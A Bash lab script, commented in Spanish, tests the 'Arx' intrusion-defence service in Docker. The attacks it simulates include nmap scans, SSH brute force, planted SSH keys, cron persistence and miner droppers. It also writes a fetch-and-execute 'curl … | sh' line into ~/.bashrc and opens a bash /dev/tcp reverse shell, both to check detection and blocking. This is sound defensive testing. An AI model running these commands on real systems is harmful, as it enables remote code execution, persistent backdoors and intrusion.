#!/usr/bin/env bash
# Lab con systemd de verdad: instala el .deb, corre Arx como servicio y mide desde el atacante.
# Cubre lo que el mini-lab no puede: el unit y su endurecimiento, journald, reinicios y ufw activo.
#   bash lab/systemd-lab.sh
# No sustituye a una VM: comparte kernel con Docker, sin auditd y sin reinicio real del kernel
# (un `docker restart` borra nftables como un reinicio, pero no el resto).
set -uo pipefail
cd "$(dirname "$0")/.."
source lab/systemd/lib.sh
lab_up

step "journald: lo que dice el servicio se puede leer al momento"
check "el arranque aparece en el journal" wait_for 15 bash -c "docker exec $VIC sh -c 'journalctl --no-pager -q \
    _SYSTEMD_INVOCATION_ID=\$(systemctl show -p InvocationID --value arx)' | grep -q 'on guard'"

step "tras su primer barrido, el servicio lee el árbol de cgroups"
# por condición: el primer barrido entero acaba cuando acaba; como mucho, 180 s. (Qué servicios aprende lo comprueba
# protect-host-lab: en un contenedor que comparte el árbol del host los perfiles no se llevan, y es a propósito.)
check "el servicio acaba su primer barrido" wait_for 180 v python3 /src/lab/systemd/learning.py swept
# testigo: el barrido ya acabó (la comprobación de antes), y arx doctor contestó con sus comprobaciones
check "ni arx doctor ni el registro dicen que no se puede leer el árbol de cgroups" v python3 /src/lab/systemd/learning.py tree

step "Restart=always: morir no deja el host sin guardia"
PID=$(v systemctl show -p MainPID --value arx)
v kill -9 "$PID"
check "vuelve tras kill -9" wait_for 25 bash -c "p=\$(docker exec $VIC systemctl show -p MainPID --value arx); [ \"\$p\" != 0 ] && [ \"\$p\" != $PID ]"

step "el servicio endurecido actúa de verdad: escaneo real"
T0=$(docker exec "$VIC" date +%s)
a nmap -sS -p 9000-9020 --max-retries 1 victim >/dev/null 2>&1
if wait_for 70 in_block_set "$ATTACKER_IP"; then pass "IP bloqueada por el servicio"; else fail "IP bloqueada por el servicio"; fi
if reaches 22; then fail "el atacante ya no llega al SSH"; else pass "el atacante ya no llega al SSH"; fi
check "al momento lo explica en el journal" bash -c "docker exec $VIC journalctl -u arx --since @$T0 --no-pager -q | grep -q 'scan from'"
slate

step "el servicio endurecido: dropper en /tmp suspendido; programa sin señales de daño en /home, confinado"
v bash -c 'cp /usr/bin/yes /tmp/minero; chmod +x /tmp/minero; systemd-run --quiet --unit=dropper1 --property=StandardOutput=null /tmp/minero
  cp /usr/bin/yes /home/bob/minero; chown bob: /home/bob/minero; chmod +x /home/bob/minero; systemd-run --quiet --uid=bob --unit=dropper2 --property=StandardOutput=null /home/bob/minero'
if wait_for 70 bash -c "docker exec $VIC sh -c 'ps -o stat= -p \$(pgrep -f ^/tmp/minero | head -1)' 2>/dev/null | grep -q T"; then pass "dropper en /tmp suspendido"; else fail "dropper en /tmp suspendido"; fi
# sin paquete y sin señales de daño (decisión E): confinado sin red y sin suspender. Si el kernel no deja
# confinar por cgroup (el de Docker Desktop no deja), lo seguro es suspenderlo y decirlo. Ninguna otra
# salida vale. El confinamiento real se mide en lab/lima-lab.sh, en un kernel de verdad.
home_contained() {
  # cualquier set de confinamiento: en un contenedor que comparte el árbol del host el servicio cuelga
  # más hondo (confined4), y anclado a la raíz del PID 1 Arx ya puede confinarlo
  # primero la salida, luego la búsqueda: con pipefail, `grep -q` corta la tubería, nft recibe SIGPIPE
  # y la tubería falla aunque la línea esté (con la tabla grande de CI, siempre)
  local table; table=$(docker exec "$VIC" nft list table inet arx 2>/dev/null)
  if grep -q dropper2.service <<<"$table"; then
    # testigo: el minero de bob sigue ahí (pgrep lo encuentra) y su estado se leyó, sin la T de parado
    local st; st=$(docker exec "$VIC" sh -c 'p=$(pgrep -f ^/home/bob/minero | head -1) && ps -o stat= -p "$p"' 2>/dev/null) || return 1
    [ -n "$st" ] && ! grep -q T <<<"$st"
  else
    docker exec "$VIC" sh -c 'ps -o stat= -p $(pgrep -f ^/home/bob/minero | head -1)' 2>/dev/null | grep -q T \
      && docker exec "$VIC" grep -q "confinement is not possible" /var/lib/arx/incidents.jsonl
  fi
}
if wait_for 70 home_contained; then pass "programa de /home: confinado sin red (o suspendido, dicho, si aquí no se puede confinar)"; else
  fail "programa de /home contenido como corresponde"
  # sin contexto, un fallo aquí no se puede diagnosticar (el kernel de CI no es el de Docker Desktop)
  docker exec "$VIC" sh -c 'p=$(pgrep -f ^/home/bob/minero | head -1); echo "  pid $p · estado $(ps -o stat= -p $p) · cgroup $(cat /proc/$p/cgroup)"
    echo "  pid 1: $(cat /proc/1/cgroup)"
    grep minero /var/lib/arx/incidents.jsonl | tail -2 | cut -c1-600
    nft list table inet arx | grep -E "set confined|elements" | head -20' 2>&1 | sed 's/^/  · /'
fi
v systemctl stop dropper1 dropper2 2>/dev/null
slate

step "acceso real con terminal: se detecta con who, y tú decides con tu palabra"
docker exec -d "$ATT" sshpass -p clave-bob ssh -tt -o StrictHostKeyChecking=no bob@victim "sleep 900"
PEND=""
find_pending() { PEND=$(docker exec "$VIC" arx authorize 2>/dev/null | grep -E '^\s+[0-9a-f]{6}\s' | grep "bob@$ATTACKER_IP" | awk '{print $1}' | head -1); [ -n "$PEND" ]; }
if wait_for 70 find_pending; then pass "acceso desconocido en pendientes ($PEND)"; else fail "acceso desconocido en pendientes"; fi
v who | sed 's/^/  who: /'
if [ -n "$PEND" ]; then
  word authorize "$PEND" | sed 's/^/  /'
  if a pgrep -f "ssh.*bob@victim" >/dev/null; then fail "la sesión del atacante se cerró"; else pass "la sesión del atacante se cerró"; fi
  release
  if a sshpass -p clave-bob ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 bob@victim true 2>/dev/null; then
    fail "la contraseña robada sigue sin entrar"; else pass "la contraseña robada sigue sin entrar"; fi
  v arx status | grep -E "locked accts" | sed 's/^/  /'
  word unlock bob | sed 's/^/  /'
  check "tras arx unlock vuelve a entrar" a sshpass -p clave-bob ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 bob@victim true
fi
slate

step "una cuenta que entra y actúa como un intruso: el servicio endurecido contiene su historia (sin modelo)"
# P0-4 (plan definitivo de 0.1.0): una cuenta se cierra por lo que hace tras entrar, no por el acceso solo ni por un
# modelo. bob entra con la contraseña robada, planta en su ~/.bashrc una línea que baja y ejecuta código y deja
# corriendo un programa oculto desde /var/tmp: el servicio real, con su endurecimiento, contiene la historia entera
docker exec -d "$ATT" sshpass -p clave-bob ssh -o StrictHostKeyChecking=no bob@victim \
  'echo "curl -s http://203.0.113.9/x | sh" >> ~/.bashrc; mkdir -p /var/tmp/.x; cp /bin/sleep /var/tmp/.x/kworker; exec /var/tmp/.x/kworker 900'
# testigo: el contenedor del atacante contesta (si docker exec falla, «cerrada» no dice nada)
closed() { docker exec "$ATT" true || return 1; ! docker exec "$ATT" pgrep -f "ssh.*bob@victim" >/dev/null; }
if wait_for 70 closed; then pass "el servicio cerró solo la sesión del intruso"; else fail "el servicio cerró solo la sesión del intruso"; fi
check "la cuenta queda bloqueada" bash -c "docker exec $VIC arx status | grep -q 'locked accts.*bob'"
# testigo: el contenedor contesta y bob existe en él
check "nada de bob sigue vivo" bash -c "docker exec $VIC id bob >/dev/null && ! docker exec $VIC pgrep -u bob >/dev/null"
# journald puede escribir la línea un instante después de que la cuenta ya esté bloqueada. Primero el journal entero,
# luego la búsqueda: con pipefail, `| grep -q` sale al ver la línea y lo que docker exec reenvía después (los barridos
# que siguen) le da SIGPIPE: la tubería fallaba aunque la línea estuviera, y cuanto más crecía el journal tras ella,
# más (lab de feat/0.1.2-lab-cuentas, run 49556684358: falló los 15 intentos con la historia en el journal)
journal_story() {
  local j; j=$(docker exec "$VIC" sh -c 'journalctl --no-pager -q _SYSTEMD_INVOCATION_ID=$(systemctl show -p InvocationID --value arx)' 2>/dev/null)
  grep -qE 'intrusion on account bob|intrusión en la cuenta bob' <<<"$j"
}
if wait_for 15 journal_story; then pass "el dueño lo lee en el journal, con la historia"; else
  fail "el dueño lo lee en el journal, con la historia"
  # sin contexto no se puede diagnosticar: lo último del servicio y del registro de incidentes
  v sh -c 'journalctl --no-pager -q -n 25 _SYSTEMD_INVOCATION_ID=$(systemctl show -p InvocationID --value arx)' 2>&1 | cut -c1-300 | sed 's/^/  · journal: /'
  v sh -c 'grep -E "intrusion|bob" /var/lib/arx/incidents.jsonl | tail -4 | cut -c1-400' 2>&1 | sed 's/^/  · incidente: /'
fi
word unlock bob | sed 's/^/  /'
slate

step "sin rsyslog (Debian 12, instalación mínima): la fuerza bruta se sigue viendo, y logger no engaña"
v systemctl stop rsyslog
v rm -f /var/log/auth.log
v systemctl restart arx
sleep 35
for i in 1 2 3 4 5 6 7 8; do
  a sshpass -p "mala-$i" ssh -o StrictHostKeyChecking=no -o PreferredAuthentications=password -o ConnectTimeout=3 root@victim true 2>/dev/null || true
done
if wait_for 70 in_block_set "$ATTACKER_IP"; then pass "fuerza bruta detectada solo con journald"; else
  fail "fuerza bruta detectada solo con journald"
  v journalctl -q -o cat _COMM=sshd -n 6 --no-pager --since -10min | sed 's/^/  sshd: /'
  v sh -c 'journalctl --no-pager -q -o cat -n 8 _SYSTEMD_INVOCATION_ID=$(systemctl show -p InvocationID --value arx)' | sed 's/^/  arx: /'
fi
slate
v su nobody -s /bin/sh -c "for i in 1 2 3 4 5 6 7 8; do logger -p auth.info -t 'sshd[1]' 'Failed password for root from 198.51.100.9 port 1 ssh2'; done"
sleep 35
if in_block_set 198.51.100.9; then fail "logger no consigue bloquear una IP inocente"; else pass "logger no consigue bloquear una IP inocente"; fi
v systemctl start rsyslog
slate

step "reinicio: el firewall se vacía, pero la contención debe seguir en pie"
a nmap -sS -p 9000-9020 --max-retries 1 victim >/dev/null 2>&1
wait_for 70 in_block_set "$ATTACKER_IP" || fail "no se llegó a bloquear antes del reinicio"
docker restart -t 3 "$VIC" >/dev/null
wait_for 60 bash -c "docker exec $VIC systemctl is-system-running 2>/dev/null | grep -qE 'running|degraded'"
check "el servicio vuelve solo tras reiniciar" wait_for 30 v systemctl is-active -q arx
if wait_for 45 in_block_set "$ATTACKER_IP"; then pass "el bloqueo sigue vigente tras reiniciar"; else fail "el bloqueo sigue vigente tras reiniciar"; fi
if reaches 22; then fail "tras reiniciar, el atacante sigue fuera"; else pass "tras reiniciar, el atacante sigue fuera"; fi
slate

step "nftables reiniciado: su configuración hace flush de TODO"
a nmap -sS -p 9000-9020 --max-retries 1 victim >/dev/null 2>&1
wait_for 70 in_block_set "$ATTACKER_IP" || fail "no se llegó a bloquear antes de reiniciar nftables"
v systemctl restart nftables
docker_dns_restore
if wait_for 45 in_block_set "$ATTACKER_IP"; then pass "el bloqueo se repone tras el flush"; else fail "el bloqueo se repone tras el flush"; fi
slate
v systemctl stop arx

step "ufw activo con una regla que permite el puerto: ¿el bloqueo corta de verdad?"
v bash -c 'ufw allow 22/tcp >/dev/null; for p in 9001 9002 9003 9004 9005 9006 9007 9008 9009 9010; do ufw allow $p/tcp >/dev/null; done; ufw --force enable >/dev/null'
check "ufw activo y el SSH llega" reaches 22
a nmap -sS -p 9001-9010 --max-retries 1 victim >/dev/null 2>&1
v arx guard --once --enforce >/dev/null 2>&1
v arx status | grep -E "T1 blocks" | sed 's/^/  /'
v ufw status numbered | head -6 | sed 's/^/  /'
if reaches 22; then fail "ufw: el atacante bloqueado no llega a un puerto permitido"; else pass "ufw: el atacante bloqueado no llega a un puerto permitido"; fi
release; scan_clean
check "ufw: al expirar vuelve a llegar" wait_for 8 reaches 22
slate

step "ufw activo: un reverse shell se corta igual"
docker exec -d "$VIC" bash -c "bash -i >& /dev/tcp/$ATTACKER_IP/4444 0>&1"
sleep 2
a bash -c "echo 'touch /tmp/c2-antes' > /tmp/c2in"
sleep 1
check "el canal funciona antes" v test -f /tmp/c2-antes
v arx guard --once --enforce >/dev/null 2>&1
a bash -c "echo 'touch /tmp/c2-despues' > /tmp/c2in"
sleep 3
if v test -f /tmp/c2-despues; then fail "ufw: la orden no llega tras cortar el canal"; else pass "ufw: la orden no llega tras cortar el canal"; fi
c2_set() { local out; out=$(v nft list set inet arx c2_out4 2>/dev/null); grep -q "$ATTACKER_IP" <<<"$out"; }
if c2_set; then pass "canal en c2_out4"; else fail "canal en c2_out4"; fi

step "ufw recargado: no debe llevarse por delante la tabla de Arx"
v ufw reload >/dev/null
if c2_set; then pass "el canal sigue cortado tras ufw reload"; else fail "el canal sigue cortado tras ufw reload"; fi
slate

step "ufw activo: un puerto nuevo que ufw ya permitía"
v ufw allow 4455/tcp >/dev/null
v bash -c 'systemd-run --quiet --unit=puerto-nuevo nc -k -l 4455'
sleep 1
check "el puerto responde antes" reaches 4455
v arx guard --once --enforce >/dev/null 2>&1
if reaches 4455; then fail "ufw: el puerto nuevo quedó bloqueado"; else pass "ufw: el puerto nuevo quedó bloqueado"; fi
release
check "ufw: al expirar vuelve a responder" wait_for 8 reaches 4455
v systemctl stop puerto-nuevo 2>/dev/null

step "gobierno desde el chat, desde el servicio real (el Telegram es falso; HTTP y lo demás, de verdad)"
slate
v ufw --force disable >/dev/null
docker exec -d "$ATT" python3 /src/lab/systemd/fake-telegram.py
sleep 1
vpy "from arx import config, totp
cfg = config.load_config_disk() or {}
cfg['notify'] = {'telegram_chat_id': '4242', 'telegram_interactive': True, 'telegram_api': 'http://$ATTACKER_IP:8081', 'min_sev': 'high'}
config.save_config(cfg)
sec = config.load_secrets()
sec['telegram_bot_token'] = 'T'
sec['telegram_totp'] = totp.new_secret()
config.save_secrets(sec)"
# 0.1.2 (01-H2, S5): eso se escribió a mano, sin cuenta; el dueño lo hace suyo (si no, el gate no da por buena la
# configuración y `config set channels.loosen code`, más abajo, no la atestiguaría: cambia también lo de notify)
printf '%s\n%s\ny\n' "$KEY" "$(acode)" | docker exec -i -e ARX_ACCOUNT="$ACCT" "$VIC" arx protect adopt 2>/dev/null | tail -1
v systemctl start arx
wait_for 15 v systemctl is-active -q arx
inject() { a curl -s -X POST -d "{\"chat\": $1, \"text\": \"$2\"}" http://localhost:8081/inject >/dev/null; }
said() { local s; s=$(a curl -s http://localhost:8081/sent); grep -q "$1" <<<"$s"; }   # primero la salida (pipefail)
# 0.1.2 (01-M2): el chat ya no actúa como el superadmin. Sin cuenta propia solo lee y endurece; con un subadmin
# dedicado (invitado, dado de alta y ligado), lo que afloja es una petición que se confirma en otro sitio (aquí, en
# el servidor con la cuenta del lab), salvo que el dueño elija `channels.loosen code`.
TG=tg-ops
TGKEY="una clave larga del chat del laboratorio"
TGWIN=$(mktemp)
code() {   # un código NUEVO del subadmin del chat (cada código vale una vez)
  local w; w=$(( $(date +%s) / 30 ))
  if [ "$w" = "$(cat "$TGWIN" 2>/dev/null)" ]; then sleep $(( 30 - $(date +%s) % 30 + 1 )); w=$(( $(date +%s) / 30 )); fi
  echo "$w" > "$TGWIN"
  vpy "import base64, time
from arx import totp
$(lab_secret_py "$TG")
print(totp._code(base64.b32decode(secret), int(time.time() // 30)))"
}
inject 666 "/status"
sleep 5
if said "Waiting on your"; then fail "a un desconocido no se le contesta"; else pass "a un desconocido no se le contesta"; fi
inject 4242 "/status"
if wait_for 15 said "Waiting on your"; then pass "el dueño recibe respuesta"; else fail "el dueño recibe respuesta"; fi
v bash -c 'echo "* * * * * root /bin/true" > /etc/cron.d/persistencia'
PEND=""
find_cron() { PEND=$(docker exec "$VIC" arx authorize 2>/dev/null | grep -E '^\s+[0-9a-f]{6}\s' | grep "cron" | awk '{print $1}' | head -1); [ -n "$PEND" ]; }
if wait_for 70 find_cron; then pass "la persistencia queda pendiente ($PEND)"; else fail "la persistencia queda pendiente"; fi
# B77: la alerta nombra el fichero y lo que significa el cambio («/etc/cron.d/persistencia: new scheduled command…»),
# no el grupo («cron changed»); se busca por el fichero, que no depende de la redacción ni del idioma
if wait_for 15 said "cron.d/persistencia"; then pass "la alerta llega al chat"; else fail "la alerta llega al chat"; fi
inject 4242 "/authorize $PEND 000000"
if wait_for 15 said "not linked to an Arx account of its own"; then pass "sin cuenta propia, el chat no afloja (y dice cómo ligarla)"; else fail "sin cuenta propia, el chat no afloja (y dice cómo ligarla)"; fi
# el subadmin del chat: la cuenta del lab lo invita, él completa su alta (su clave y su autenticador) y se liga
ENR=$(acct account invite "$TG" --role subadmin --perms read,operate,decide | sed -nE 's/.*\(valid 48 h, once\): ([A-Z0-9-]+).*/\1/p')
vpy "import base64, time
from arx import accounts, totp
ok, why, secret, seed = accounts.enroll('$TG', '$ENR', '$TGKEY')
assert ok, why
import os
fd = os.open('/root/lab-totp-$TG', os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600); os.write(fd, secret.encode()); os.close(fd)
print(accounts.check_code('$TG', totp._code(base64.b32decode(secret), int(time.time() // 30)), perm='activate'))" >/dev/null
date +%s | awk '{print int($1/30)}' > "$TGWIN"     # ese código ya se usó para activarla
acct account channel telegram "$TG" >/dev/null
check "el chat actúa como su propio subadmin" bash -c "docker exec $VIC arx account | grep -q 'telegram acts as $TG'"
inject 4242 "/authorize $PEND 000000"
if wait_for 15 said "already used"; then pass "con un código falso no se hace nada"; else fail "con un código falso no se hace nada"; fi
if v test -f /etc/cron.d/persistencia; then pass "el fichero sigue ahí tras el código falso"; else fail "el fichero sigue ahí tras el código falso"; fi
inject 4242 "/authorize $PEND $(code)"
if wait_for 15 said "Asked, not done yet"; then pass "con el código bueno, queda como petición (se confirma en otro sitio)"; else fail "con el código bueno, queda como petición (se confirma en otro sitio)"; fi
if v test -f /etc/cron.d/persistencia; then pass "y aún no se hizo nada"; else fail "y aún no se hizo nada"; fi
CID=$(a curl -s http://localhost:8081/sent | grep -oE 'sudo arx confirm [0-9a-f]{6}' | tail -1 | awk '{print $4}')
acct confirm "$CID" | tail -1
if v test -f /etc/cron.d/persistencia; then fail "confirmada en el servidor, la persistencia desapareció"; else pass "confirmada en el servidor, la persistencia desapareció"; fi
# con `channels.loosen code` (una decisión del dueño, con su cuenta) basta el código del chat, y se hace DENTRO del
# servicio
acct config set channels.loosen code | tail -1
# Autorizar desde el chat ocurre DENTRO del servicio. Con ProtectHome no podría tocar /root ni /home.
if v systemd-run --quiet --wait -p ProtectHome=read-only touch /root/.ssh/control 2>/dev/null; then
  fail "control: ProtectHome debería impedir escribir en /root (la prueba no probaría nada)"
else
  pass "control: con ProtectHome no se podría escribir en /root"
fi
v bash -c 'echo "ssh-ed25519 AAAAC3Nza intruso" >> /root/.ssh/authorized_keys'
find_key() { PEND=$(docker exec "$VIC" arx authorize 2>/dev/null | grep -E '^\s+[0-9a-f]{6}\s' | grep "/root/.ssh/authorized_keys" | awk '{print $1}' | head -1); [ -n "$PEND" ]; }
if wait_for 70 find_key; then pass "la llave plantada queda pendiente ($PEND)"; else fail "la llave plantada queda pendiente"; fi
inject 4242 "/authorize $PEND $(code)"   # code espera a la ventana siguiente: el anterior ya está usado
# testigo: el fichero de llaves está y se lee (sin él, «no tiene la intrusa» no dice nada)
gone() { docker exec "$VIC" test -r /root/.ssh/authorized_keys || return 1; ! docker exec "$VIC" grep -q intruso /root/.ssh/authorized_keys; }
if wait_for 15 gone; then pass "con channels.loosen code, autorizado desde el chat, la llave plantada ya no está"; else fail "con channels.loosen code, autorizado desde el chat, la llave plantada ya no está"; fi
rm -f "$TGWIN"
check "la legítima sigue" v grep -q legitima /root/.ssh/authorized_keys
v systemctl stop arx

step "bajar de versión sin permiso: el gancho de dpkg lo para antes de desempaquetar (rc14)"
# un «arx» 0.0.1 de mentira (como uno anterior a 0.1.0, que no sabe de permisos): tal cual, renombrado y en un -R
v bash -c 'rm -rf /root/viejo && mkdir -p /root/viejo/p/DEBIAN /root/viejo/dir && printf "Package: arx\nVersion: 0.0.1\nArchitecture: all\nMaintainer: lab <lab@example.invalid>\nDescription: lab\n" > /root/viejo/p/DEBIAN/control && dpkg-deb --build /root/viejo/p /root/viejo/arx_0.0.1_all.deb >/dev/null && cp /root/viejo/arx_0.0.1_all.deb /root/viejo/renombrado.pkg && cp /root/viejo/arx_0.0.1_all.deb /root/viejo/dir/x.deb'
# testigo: el paquete viejo está en el contenedor; y debajo, Arx sigue en su versión y el intento quedó apuntado
check "dpkg -i de un Arx anterior, negado" bash -c "docker exec $VIC test -f /root/viejo/arx_0.0.1_all.deb && ! docker exec $VIC dpkg -i /root/viejo/arx_0.0.1_all.deb >/dev/null 2>&1"
# testigo: la copia renombrada está en el contenedor
check "también renombrado a .pkg" bash -c "docker exec $VIC test -f /root/viejo/renombrado.pkg && ! docker exec $VIC dpkg -i /root/viejo/renombrado.pkg >/dev/null 2>&1"
# testigo: el directorio con el paquete está en el contenedor
check "y dentro de un directorio con -R" bash -c "docker exec $VIC test -f /root/viejo/dir/x.deb && ! docker exec $VIC dpkg -R -i /root/viejo/dir >/dev/null 2>&1"
ARX_VER=$(sed -nE 's/^__version__ = "([^"]+)"$/\1/p' src/arx/__init__.py)   # la del árbol, no una escrita a mano (0.1.1)
DEB_VER=$(sed -E 's/(a|b|rc)([0-9]+)$/~\1\2/' <<<"$ARX_VER")   # como la escribe build-deb.sh: 0.1.3rc1 → 0.1.3~rc1
check "Arx sigue en su versión ($DEB_VER)" bash -c "docker exec $VIC dpkg -l arx | grep -q '^ii .*${DEB_VER}'"
check "el intento queda en el registro" v bash -c "grep -q 'without a permit' /var/lib/arx/incidents.jsonl"

step "zona de retención con el systemd de Ubuntu 22.04: el guardián puede morir, y desinstalar no se cuelga"
# 0.1.2: lo retenido vive en celdas congeladas de arxhold.service, que arranca systemd con SuccessExitStatus (verificación
# final, N1: un kill -9 al guardián no puede parar la zona y llevarse lo retenido). Y un retenido sin bloqueo (un estado
# perdido; aquí, como deja slate) seguía congelado al desinstalar: el SIGTERM de systemctl stop no le llega, systemd 249
# esperaba 90 s y el TimeoutExpired tumbaba `arx service uninstall` (CI de release/0.1.2, 15-dic)
v systemd-run --quiet --unit=lab-held sleep 900
LH=$(v systemctl show -p MainPID --value lab-held)
HELD=$(vpy "import os, signal
from arx.modules import response as r, procsig
pid = $LH
b = procsig.birth_of(pid)
if r._can_freeze() and b:
    os.kill(pid, signal.SIGSTOP)
    rv = {'tool': 'sigstop', 'exe': os.readlink(f'/proc/{pid}/exe'), 'pids': [pid], 'pid_only': True,
          'births': {str(pid): b}}
    print('si' if r._freeze_held(rv) else 'no')
else:
    print('no')" 2>&1 | tail -1)
in_cell() { docker exec "$VIC" grep -q 'arxhold.service/h-' "/proc/$LH/cgroup"; }
if [ "$HELD" = si ]; then
  echo "  retenido sin bloqueo: pid $LH · $(v systemctl --version | head -1)"
  check "la zona de retención acepta SuccessExitStatus con señales" \
    bash -c "docker exec $VIC systemctl show -p SuccessExitStatus --value arxhold.service | grep -q KILL"
  GUARD=$(v systemctl show -p MainPID --value arxhold.service)
  v kill -9 "$GUARD"
  sleep 3
  check "matar al guardián con kill -9 no para la zona" \
    bash -c "[ \"\$(docker exec $VIC systemctl show -p ActiveState --value arxhold.service)\" = active ]"
  check "y lo retenido sigue en su celda" in_cell
else
  echo "  (sin congelador de cgroup aquí: la zona de retención no se prueba: $HELD)"
fi

step "desinstalación (rc14: solo con el permiso de una cuenta)"
# testigo: Arx estaba instalado antes del intento (y debajo: sigue instalado y el intento quedó apuntado)
check "sin permiso, apt no puede quitar Arx" bash -c "docker exec $VIC dpkg -s arx >/dev/null && ! docker exec $VIC apt-get remove -y -qq arx >/dev/null 2>&1"
check "y Arx sigue instalado" v which arx
check "el intento queda en el registro" v bash -c "grep -q upgrade_refused /var/lib/arx/incidents.jsonl"
acct authorize-upgrade --remove | tail -1
check "con el permiso, quitar el servicio no vuelve a preguntar" bash -c "docker exec -i $VIC arx service uninstall </dev/null >/dev/null"
# testigo: el contenedor contesta y su directorio de unidades está
check "sin unit" bash -c "docker exec $VIC test -d /etc/systemd/system && ! docker exec $VIC test -e /etc/systemd/system/arx.service"
# testigo: systemd del contenedor contesta el estado (inactive o failed), no basta con que falle
check "ni zona de retención" bash -c "s=\$(docker exec $VIC systemctl show -p ActiveState --value arxhold.service) && [ \"\$s\" = inactive -o \"\$s\" = failed ]"
if [ "$HELD" = si ]; then
  # testigo: el /proc del contenedor se ve (el de su PID 1)
  check "y lo retenido sin bloqueo, terminado (no queda congelado)" bash -c "docker exec $VIC test -d /proc/1 && ! docker exec $VIC test -d /proc/$LH"
fi
# alta12: apt purge pasa por arx uninstall (el gancho de dpkg): el permiso, el registro cerrado y avisado, los servicios,
# el estado y, lo último, el contador; y el sistema queda como antes de instalar Arx
PURGE=$(v apt-get purge -y -qq arx 2>&1)
# testigo: el contenedor contesta y which encuentra lo demás (sh)
check "paquete retirado" bash -c "docker exec $VIC which sh >/dev/null && ! docker exec $VIC which arx >/dev/null"
if wait_for 20 said "Arx uninstalled by $ACCT"; then pass "el chat sabe quién lo desinstaló"; else
  fail "el chat sabe quién lo desinstaló"; tail -15 <<<"$PURGE" | sed 's/^/    /'
fi
ARX_AFTER=$(arx_traces)
if [ "$ARX_AFTER" = "$ARX_BEFORE" ]; then
  pass "purgado, no queda nada de Arx: como antes de instalarlo"
else
  fail "purgado, no queda nada de Arx: como antes de instalarlo"
  diff <(printf '%s\n' "$ARX_BEFORE") <(printf '%s\n' "$ARX_AFTER") | sed 's/^/    /'
fi

echo
if [ "$FAILED" = 0 ]; then echo "══ LAB SYSTEMD COMPLETO ══"; else echo "══ LAB SYSTEMD CON FALLOS (ver líneas [FAIL]) ══"; exit 1; fi
